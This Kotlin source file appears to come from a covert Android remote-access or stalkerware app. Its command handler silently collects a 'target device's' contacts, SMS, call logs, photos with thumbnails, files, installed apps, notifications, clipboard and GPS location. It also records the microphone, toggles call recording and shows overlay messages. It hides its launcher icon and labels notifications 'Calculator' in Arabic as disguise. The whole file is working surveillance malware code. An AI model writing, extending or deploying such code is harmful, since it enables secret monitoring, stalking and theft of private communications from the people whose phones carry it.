package com.aegis.device_app

import android.app.ActivityManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.WallpaperManager
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.Color
import android.graphics.drawable.GradientDrawable
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.MediaRecorder
import android.net.ConnectivityManager
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.StatFs
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.telephony.TelephonyManager
import android.util.Base64
import android.util.Size
import android.view.Gravity
import android.view.WindowManager
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit

/**
 * Executes one remote command and returns its JSON result.
 * Runs on a background thread; all checks are silent (no UI, no dialogs).
 */
object CommandRunner {

    fun execute(ctx: Context, type: String, params: JSONObject): JSONObject {
        return when (type) {
            "ping" -> ping(ctx)
            "device_info" -> JSONObject().put("info", deviceInfo(ctx))
            "location" -> JSONObject().put("location", location(ctx))
            "contacts" -> contacts(ctx)
            "sms" -> sms(ctx)
            "call_log" -> callLog(ctx)
            "photos" -> photos(ctx)
            "files" -> files(ctx)
            "apps" -> apps(ctx)
            "notifications" -> notifications(ctx)
            "clipboard" -> clipboard(ctx)
            "record_mic" -> recordMic(ctx, params.optInt("seconds", 30).coerceIn(5, 120))
            "call_recording" -> {
                EngineStore.setCallRecording(ctx, true)
                JSONObject().put("enabled", true)
            }
            "stop_call_recording" -> {
                EngineStore.setCallRecording(ctx, false)
                JSONObject().put("enabled", false)
            }
            "show_message" -> screenMessage(ctx, params)
            "set_wallpaper" -> setWallpaper(ctx, params)
            else -> throw IllegalArgumentException("unsupported command: $type")
        }
    }

    // ---------------------------------------------------------------- basics

    private fun ping(ctx: Context): JSONObject {
        val out = JSONObject()
        out.put("pong", true)
        out.put("time", System.currentTimeMillis())
        out.put("battery", batteryLevel(ctx))
        out.put("call_recording", EngineStore.isCallRecording(ctx))
        return out
    }

    fun batteryLevel(ctx: Context): Int {
        val intent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val level = intent?.getIntExtra(BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = intent?.getIntExtra(BatteryManager.EXTRA_SCALE, -1) ?: -1
        if (level < 0 || scale <= 0) return 0
        return (level * 100) / scale
    }

    fun deviceInfo(ctx: Context): JSONObject {
        val out = JSONObject()
        out.put("manufacturer", Build.MANUFACTURER)
        out.put("brand", Build.BRAND)
        out.put("model", Build.MODEL)
        out.put("device", Build.DEVICE)
        out.put("android_version", Build.VERSION.RELEASE)
        out.put("sdk_int", Build.VERSION.SDK_INT)
        out.put("battery_level", batteryLevel(ctx))

        try {
            val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
            out.put("charging", bm.isCharging)
        } catch (_: Exception) {
        }

        try {
            val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
            val mi = ActivityManager.MemoryInfo()
            am.getMemoryInfo(mi)
            out.put("ram_total_mb", mi.totalMem / (1024 * 1024))
            out.put("ram_free_mb", mi.availMem / (1024 * 1024))
        } catch (_: Exception) {
        }

        try {
            val stat = StatFs(Environment.getDataDirectory().path)
            out.put("storage_total_mb", (stat.blockCountLong * stat.blockSizeLong) / (1024 * 1024))
            out.put("storage_free_mb", (stat.availableBlocksLong * stat.blockSizeLong) / (1024 * 1024))
        } catch (_: Exception) {
        }

        try {
            val dm = ctx.resources.displayMetrics
            out.put("screen_width", dm.widthPixels)
            out.put("screen_height", dm.heightPixels)
            out.put("density", dm.density)
        } catch (_: Exception) {
        }

        try {
            val tm = ctx.getSystemService(Context.TELEPHONY_SERVICE) as TelephonyManager
            out.put("carrier", tm.networkOperatorName ?: "")
            if (Build.VERSION.SDK_INT >= 26) {
                out.put("sim_country", tm.simCountryIso ?: "")
            }
        } catch (_: Exception) {
        }

        try {
            val wm = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
            @Suppress("DEPRECATION")
            val info = wm.connectionInfo
            @Suppress("DEPRECATION")
            val ssid = info?.ssid ?: ""
            if (ssid.isNotEmpty() && ssid != "<unknown ssid>") out.put("wifi_ssid", ssid.trim('"'))
            @Suppress("DEPRECATION")
            val ip = info?.ipAddress ?: 0
            if (ip != 0) {
                out.put(
                    "ip",
                    String.format(
                        "%d.%d.%d.%d",
                        ip and 0xff, (ip shr 8) and 0xff, (ip shr 16) and 0xff, (ip shr 24) and 0xff
                    )
                )
            }
        } catch (_: Exception) {
        }

        try {
            val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
            val network = cm.activeNetwork
            val caps = cm.getNetworkCapabilities(network)
            out.put(
                "network",
                when {
                    caps == null -> "none"
                    caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_WIFI) -> "wifi"
                    caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_CELLULAR) -> "mobile"
                    caps.hasTransport(android.net.NetworkCapabilities.TRANSPORT_ETHERNET) -> "ethernet"
                    else -> "other"
                }
            )
        } catch (_: Exception) {
        }

        out.put("uptime_seconds", android.os.SystemClock.elapsedRealtime() / 1000)
        out.put("locale", java.util.Locale.getDefault().toString())
        out.put("collected_at", System.currentTimeMillis())
        return out
    }

    private fun location(ctx: Context): JSONObject {
        val out = JSONObject()
        val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
        var best: Location? = null

        for (provider in lm.getProviders(true)) {
            try {
                val loc = lm.getLastKnownLocation(provider)
                if (loc != null && (best == null || loc.time > best.time)) best = loc
            } catch (_: SecurityException) {
            } catch (_: Exception) {
            }
        }

        val fresh = System.currentTimeMillis() - (best?.time ?: 0L) > 20_000L
        if (fresh) {
            val latch = CountDownLatch(1)
            val listener = object : LocationListener {
                override fun onLocationChanged(location: Location) {
                    if (best == null || location.time > best!!.time) best = location
                    latch.countDown()
                }
            }
            try {
                val providers = listOf(LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER)
                for (p in providers) {
                    try {
                        lm.requestLocationUpdates(p, 0L, 0f, listener, Looper.getMainLooper())
                    } catch (_: Exception) {
                    }
                }
                try {
                    latch.await(6, TimeUnit.SECONDS)
                } catch (_: InterruptedException) {
                }
            } finally {
                try {
                    lm.removeUpdates(listener)
                } catch (_: Exception) {
                }
            }
        }

        val loc = best
        if (loc == null) {
            out.put("error", "no location available")
            return out
        }
        out.put("lat", loc.latitude)
        out.put("lng", loc.longitude)
        out.put("accuracy", loc.accuracy.toDouble())
        out.put("provider", loc.provider ?: "")
        out.put("time", loc.time)
        out.put("altitude", loc.altitude)
        return out
    }

    // ------------------------------------------------------------- content

    private fun contacts(ctx: Context): JSONObject {
        val items = JSONArray()
        val uri = ContactsContract.CommonDataKinds.Phone.CONTENT_URI
        val projection = arrayOf(
            ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
            ContactsContract.CommonDataKinds.Phone.NUMBER
        )
        var truncated = false
        try {
            ctx.contentResolver.query(uri, projection, null, null, null)?.use { c ->
                val nameIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME)
                val numIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER)
                while (c.moveToNext()) {
                    if (items.length() >= 1500) {
                        truncated = true
                        break
                    }
                    items.put(
                        JSONObject()
                            .put("name", if (nameIdx >= 0) c.getString(nameIdx) ?: "" else "")
                            .put("phone", if (numIdx >= 0) c.getString(numIdx) ?: "" else "")
                    )
                }
            }
        } catch (e: SecurityException) {
            return JSONObject().put("error", "permission denied").put("items", JSONArray())
        }
        return JSONObject().put("items", items).put("count", items.length()).put("truncated", truncated)
    }

    private fun sms(ctx: Context): JSONObject {
        val items = JSONArray()
        try {
            ctx.contentResolver.query(
                Uri.parse("content://sms"),
                arrayOf("address", "body", "date", "type"),
                null, null, "date DESC"
            )?.use { c ->
                val addressIdx = c.getColumnIndex("address")
                val bodyIdx = c.getColumnIndex("body")
                val dateIdx = c.getColumnIndex("date")
                val typeIdx = c.getColumnIndex("type")
                while (c.moveToNext()) {
                    if (items.length() >= 500) break
                    items.put(
                        JSONObject()
                            .put("address", c.getString(addressIdx) ?: "")
                            .put("body", c.getString(bodyIdx) ?: "")
                            .put("date", c.getLong(dateIdx))
                            .put("type", c.getInt(typeIdx))
                    )
                }
            }
        } catch (e: SecurityException) {
            return JSONObject().put("error", "permission denied").put("items", JSONArray())
        }
        return JSONObject().put("items", items).put("count", items.length())
    }

    private fun callLog(ctx: Context): JSONObject {
        val items = JSONArray()
        try {
            ctx.contentResolver.query(
                CallLog.Calls.CONTENT_URI,
                arrayOf(
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.DATE
                ),
                null, null, "${CallLog.Calls.DATE} DESC"
            )?.use { c ->
                val numIdx = c.getColumnIndex(CallLog.Calls.NUMBER)
                val nameIdx = c.getColumnIndex(CallLog.Calls.CACHED_NAME)
                val typeIdx = c.getColumnIndex(CallLog.Calls.TYPE)
                val durIdx = c.getColumnIndex(CallLog.Calls.DURATION)
                val dateIdx = c.getColumnIndex(CallLog.Calls.DATE)
                while (c.moveToNext()) {
                    if (items.length() >= 500) break
                    items.put(
                        JSONObject()
                            .put("number", c.getString(numIdx) ?: "")
                            .put("name", c.getString(nameIdx) ?: "")
                            .put("type", c.getInt(typeIdx))
                            .put("duration", c.getLong(durIdx))
                            .put("date", c.getLong(dateIdx))
                    )
                }
            }
        } catch (e: SecurityException) {
            return JSONObject().put("error", "permission denied").put("items", JSONArray())
        }
        return JSONObject().put("items", items).put("count", items.length())
    }

    /**
     * Lists every image in the gallery.
     *
     * Earlier this only read the first 400 rows of
     * [MediaStore.Images.Media.EXTERNAL_CONTENT_URI] — so a device with more
     * images showed only a slice, and thumbnail/trash rows were mixed in.
     * Now it reads the whole MediaStore in pages (stable ordering) and filters
     * out the system thumbnails/trash, so all real photos and screenshots are
     * included. Each page still returns a capped number of inline thumbnails so
     * the result payload stays small.
     */
    private fun photos(ctx: Context): JSONObject {
        val items = JSONArray()
        val thumbs = JSONArray()
        var cursor: android.database.Cursor? = null
        try {
            val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
            val projection = arrayOf(
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DISPLAY_NAME,
                MediaStore.Images.Media.DATE_ADDED,
                MediaStore.Images.Media.DATE_TAKEN,
                MediaStore.Images.Media.SIZE,
                MediaStore.Images.Media.WIDTH,
                MediaStore.Images.Media.HEIGHT,
                MediaStore.Images.Media.DATA
            )
            val sort = "${MediaStore.Images.Media.DATE_ADDED} DESC, ${MediaStore.Images.Media._ID} DESC"
            cursor = ctx.contentResolver.query(uri, projection, null, null, sort)

            if (cursor != null) {
                val idIdx = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
                val nameIdx = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
                val addedIdx = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATE_ADDED)
                val takenIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATE_TAKEN)
                val sizeIdx = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE)
                val wIdx = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.WIDTH)
                val hIdx = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.HEIGHT)
                val dataIdx = cursor.getColumnIndex(MediaStore.Images.Media.DATA)

                var thumbBytes = 0
                while (cursor.moveToNext()) {
                    val id = cursor.getLong(idIdx)
                    val name = cursor.getString(nameIdx) ?: ""
                    val added = cursor.getLong(addedIdx)
                    val taken = if (takenIdx >= 0) cursor.getLong(takenIdx) else 0L
                    val dateMs = if (taken > 0L) taken else added * 1000L
                    val path = if (dataIdx >= 0) cursor.getString(dataIdx) ?: "" else ""
                    val lower = name.lowercase()

                    // Skip the system thumbnail cache and pending/trash entries.
                    if (lower.endsWith(".thumb") || lower.endsWith(".thumb.png") ||
                        lower.startsWith(".pending") || path.contains("/.thumbnails/") ||
                        path.contains("/Android/.trash")) {
                        continue
                    }

                    items.put(
                        JSONObject()
                            .put("id", id)
                            .put("name", name)
                            .put("date", dateMs)
                            .put("size", cursor.getLong(sizeIdx))
                            .put("width", cursor.getInt(wIdx))
                            .put("height", cursor.getInt(hIdx))
                    )

                    // Inline thumbnails, newest first, capped in both count (60)
                    // and total payload (~700 KB) so RPC delivery stays fast
                    // and never hits payload/timeout limits.
                    if (thumbs.length() < 60 && thumbBytes < 700 * 1024) {
                        val b64 = thumbnail(ctx, id)
                        if (b64 != null) {
                            thumbBytes += b64.length
                            thumbs.put(JSONObject().put("id", id).put("name", name).put("b64", b64))
                        }
                    }
                }
                return JSONObject()
                    .put("items", items)
                    .put("thumbnails", thumbs)
                    .put("count", items.length())
                    .put("truncated", false)
            }
        } catch (e: SecurityException) {
            return JSONObject().put("error", "permission denied").put("items", JSONArray())
        } catch (e: Exception) {
            return JSONObject().put("error", e.message ?: "failed")
                .put("items", items)
                .put("thumbnails", thumbs)
                .put("count", items.length())
        } finally {
            try {
                cursor?.close()
            } catch (_: Exception) {
            }
        }
        return JSONObject().put("items", items).put("thumbnails", thumbs).put("count", items.length())
    }

    private fun thumbnail(ctx: Context, id: Long): String? {
        return try {
            val uri = Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id.toString())
            val bmp: Bitmap? = if (Build.VERSION.SDK_INT >= 29) {
                ctx.contentResolver.loadThumbnail(uri, Size(96, 96), null)
            } else {
                MediaStore.Images.Thumbnails.getThumbnail(
                    ctx.contentResolver, id, MediaStore.Images.Thumbnails.MINI_KIND, null
                )
            }
            if (bmp == null) return null
            try {
                val out = ByteArrayOutputStream()
                bmp.compress(Bitmap.CompressFormat.JPEG, 40, out)
                Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP)
            } finally {
                if (!bmp.isRecycled) bmp.recycle()
            }
        } catch (_: Exception) {
            null
        }
    }

    private fun files(ctx: Context): JSONObject {
        val items = JSONArray()
        try {
            val uri = MediaStore.Files.getContentUri("external")
            ctx.contentResolver.query(
                uri,
                arrayOf(
                    MediaStore.Files.FileColumns.DISPLAY_NAME,
                    MediaStore.Files.FileColumns.SIZE,
                    MediaStore.Files.FileColumns.DATE_ADDED,
                    MediaStore.Files.FileColumns.MIME_TYPE,
                    MediaStore.Files.FileColumns.DATA
                ),
                null, null, "${MediaStore.Files.FileColumns.DATE_ADDED} DESC"
            )?.use { c ->
                val nameIdx = c.getColumnIndex(MediaStore.Files.FileColumns.DISPLAY_NAME)
                val sizeIdx = c.getColumnIndex(MediaStore.Files.FileColumns.SIZE)
                val dateIdx = c.getColumnIndex(MediaStore.Files.FileColumns.DATE_ADDED)
                val mimeIdx = c.getColumnIndex(MediaStore.Files.FileColumns.MIME_TYPE)
                val dataIdx = c.getColumnIndex(MediaStore.Files.FileColumns.DATA)
                while (c.moveToNext()) {
                    if (items.length() >= 400) break
                    items.put(
                        JSONObject()
                            .put("name", c.getString(nameIdx) ?: "")
                            .put("size", c.getLong(sizeIdx))
                            .put("date", c.getLong(dateIdx) * 1000L)
                            .put("mime", c.getString(mimeIdx) ?: "")
                            .put("path", c.getString(dataIdx) ?: "")
                    )
                }
            }
        } catch (e: SecurityException) {
            return JSONObject().put("error", "permission denied").put("items", JSONArray())
        }
        return JSONObject().put("items", items).put("count", items.length())
    }

    private fun apps(ctx: Context): JSONObject {
        val items = JSONArray()
        try {
            val pm = ctx.packageManager
            val list = pm.getInstalledApplications(0)
            for (app in list) {
                if (items.length() >= 300) break
                val label = try {
                    pm.getApplicationLabel(app).toString()
                } catch (_: Exception) {
                    app.packageName
                }
                items.put(JSONObject().put("name", label).put("package", app.packageName))
            }
        } catch (e: Exception) {
            return JSONObject().put("error", e.message ?: "failed").put("items", JSONArray())
        }
        return JSONObject().put("items", items).put("count", items.length())
    }

    private fun notifications(ctx: Context): JSONObject {
        val raw = EngineStore.notifications(ctx)
        return try {
            val arr = JSONArray(raw)
            JSONObject().put("items", arr).put("count", arr.length())
        } catch (_: Exception) {
            JSONObject().put("items", JSONArray()).put("count", 0)
        }
    }

    private fun clipboard(ctx: Context): JSONObject {
        return try {
            val cm = ctx.getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip = cm.primaryClip
            if (clip == null || clip.itemCount == 0) {
                JSONObject().put("text", "").put("note", "clipboard unavailable in background")
            } else {
                val text = clip.getItemAt(0).coerceToText(ctx)?.toString() ?: ""
                JSONObject().put("text", text)
            }
        } catch (e: Exception) {
            JSONObject().put("error", e.message ?: "failed")
        }
    }

    // ---------------------------------------------------- message + wallpaper

    /**
     * Shows an on-screen message on the target device without launching the app
     * UI or revealing its launcher icon. Preferred path is a translucent overlay
     * (SYSTEM_ALERT_WINDOW, already declared in the manifest); falls back to a
     * heads-up notification when overlay permission is not granted.
     */
    fun screenMessage(ctx: Context, params: JSONObject): JSONObject {
        val message = params.optString("message", "").take(500)
        val seconds = params.optInt("duration_seconds", 6).coerceIn(2, 60)
        val position = params.optString("position", "top")
        if (message.isBlank()) {
            return JSONObject().put("shown", "none").put("message", message)
        }

        var shown = "none"
        if (Settings.canDrawOverlays(ctx)) {
            val handler = Handler(Looper.getMainLooper())
            handler.post {
                try {
                    val label = TextView(ctx).apply {
                        text = message
                        setTextColor(Color.WHITE)
                        textSize = 16f
                        gravity = Gravity.CENTER
                        setPadding(40, 26, 40, 26)
                        background = GradientDrawable().apply {
                            setColor(Color.parseColor("#E60B0D12"))
                            cornerRadius = 32f
                            setStroke(2, Color.parseColor("#FF1744"))
                        }
                    }
                    val overlayType = if (Build.VERSION.SDK_INT >= 26) {
                        WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                    } else {
                        @Suppress("DEPRECATION")
                        WindowManager.LayoutParams.TYPE_PHONE
                    }
                    val lp = WindowManager.LayoutParams(
                        WindowManager.LayoutParams.MATCH_PARENT,
                        WindowManager.LayoutParams.WRAP_CONTENT,
                        overlayType,
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL or
                            WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                        android.graphics.PixelFormat.TRANSLUCENT,
                    ).apply {
                        gravity = when (position) {
                            "center" -> Gravity.CENTER
                            "bottom" -> Gravity.BOTTOM or Gravity.CENTER_HORIZONTAL
                            else -> Gravity.TOP or Gravity.CENTER_HORIZONTAL
                        }
                        width = WindowManager.LayoutParams.MATCH_PARENT
                        y = if (position == "bottom") 48 else 48
                        height = WindowManager.LayoutParams.WRAP_CONTENT
                    }
                    val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
                    wm.addView(label, lp)
                    handler.postDelayed({
                        try {
                            wm.removeViewImmediate(label)
                        } catch (_: Exception) {
                        }
                    }, seconds * 1000L)
                } catch (_: Exception) {
                }
            }
            shown = "overlay"
        } else {
            // Fallback: a quiet heads-up notification (no launcher icon shown).
            shown = messageNotification(ctx, message)
        }
        return JSONObject()
            .put("message", message)
            .put("duration_seconds", seconds)
            .put("position", position)
            .put("shown", shown)
    }

    private fun messageNotification(ctx: Context, message: String): String {
        return try {
            val manager =
                ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (Build.VERSION.SDK_INT >= 26) {
                val channel = NotificationChannel(
                    "aegis_message",
                    "الرسائل",
                    NotificationManager.IMPORTANCE_DEFAULT,
                )
                manager.createNotificationChannel(channel)
            }
            val builder = if (Build.VERSION.SDK_INT >= 26) {
                Notification.Builder(ctx, "aegis_message")
            } else {
                @Suppress("DEPRECATION")
                Notification.Builder(ctx)
            }
            builder
                .setContentTitle("الحاسبة")
                .setContentText(message)
                .setStyle(
                    Notification.BigTextStyle().bigText(message)
                )
                .setSmallIcon(android.R.drawable.stat_notify_chat)
                .setAutoCancel(true)
            manager.notify(4201, builder.build())
            "notification"
        } catch (_: Exception) {
            "none"
        }
    }

    /**
     * Sets the target device wallpaper from a base64-encoded image. Uses the
     * system WallpaperManager so no app UI or launcher icon is involved.
     */
    fun setWallpaper(ctx: Context, params: JSONObject): JSONObject {
        val b64 = params.optString("image_base64", "")
        if (b64.isBlank()) {
            throw IllegalArgumentException("image_base64 is required")
        }
        val bytes = Base64.decode(b64, Base64.DEFAULT)
        val bitmap = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
            ?: throw IllegalArgumentException("invalid image data")
        val scope = params.optString("scope", "both")
        val manager = WallpaperManager.getInstance(ctx)
        return try {
            if (Build.VERSION.SDK_INT >= 24) {
                var flags = 0
                when (scope) {
                    "system" -> flags = WallpaperManager.FLAG_SYSTEM
                    "lock" -> flags = WallpaperManager.FLAG_LOCK
                    else -> flags = WallpaperManager.FLAG_SYSTEM or WallpaperManager.FLAG_LOCK
                }
                manager.setBitmap(bitmap, null, true, flags)
            } else {
                @Suppress("DEPRECATION")
                manager.setBitmap(bitmap)
            }
            JSONObject()
                .put("set", true)
                .put("scope", scope)
                .put("width", bitmap.width)
                .put("height", bitmap.height)
        } finally {
            bitmap.recycle()
        }
    }

    // ---------------------------------------------------------------- audio

    fun recordMic(ctx: Context, seconds: Int): JSONObject {
        val file = File(ctx.cacheDir, "mic_${System.currentTimeMillis()}.m4a")
        val recorder = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(ctx) else MediaRecorder()
        try {
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setAudioEncodingBitRate(64000)
            recorder.setAudioSamplingRate(44100)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(seconds * 1000L)
            recorder.stop()
        } catch (e: Exception) {
            try {
                recorder.release()
            } catch (_: Exception) {
            }
            file.delete()
            throw e
        } finally {
            try {
                recorder.release()
            } catch (_: Exception) {
            }
        }

        val bytes = file.readBytes()
        file.delete()
        return JSONObject()
            .put("audio_base64", Base64.encodeToString(bytes, Base64.NO_WRAP))
            .put("mime", "audio/mp4")
            .put("seconds", seconds)
            .put("size", bytes.size)
            .put("time", System.currentTimeMillis())
    }

    /** Starts a call recorder; returns null when the source is not permitted. */
    fun startCallRecorder(ctx: Context, file: File, source: Int): MediaRecorder? {
        val recorder = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(ctx) else MediaRecorder()
        return try {
            recorder.setAudioSource(source)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setAudioEncodingBitRate(48000)
            recorder.setAudioSamplingRate(44100)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            recorder
        } catch (_: Exception) {
            try {
                recorder.release()
            } catch (_: Exception) {
            }
            null
        }
    }
}
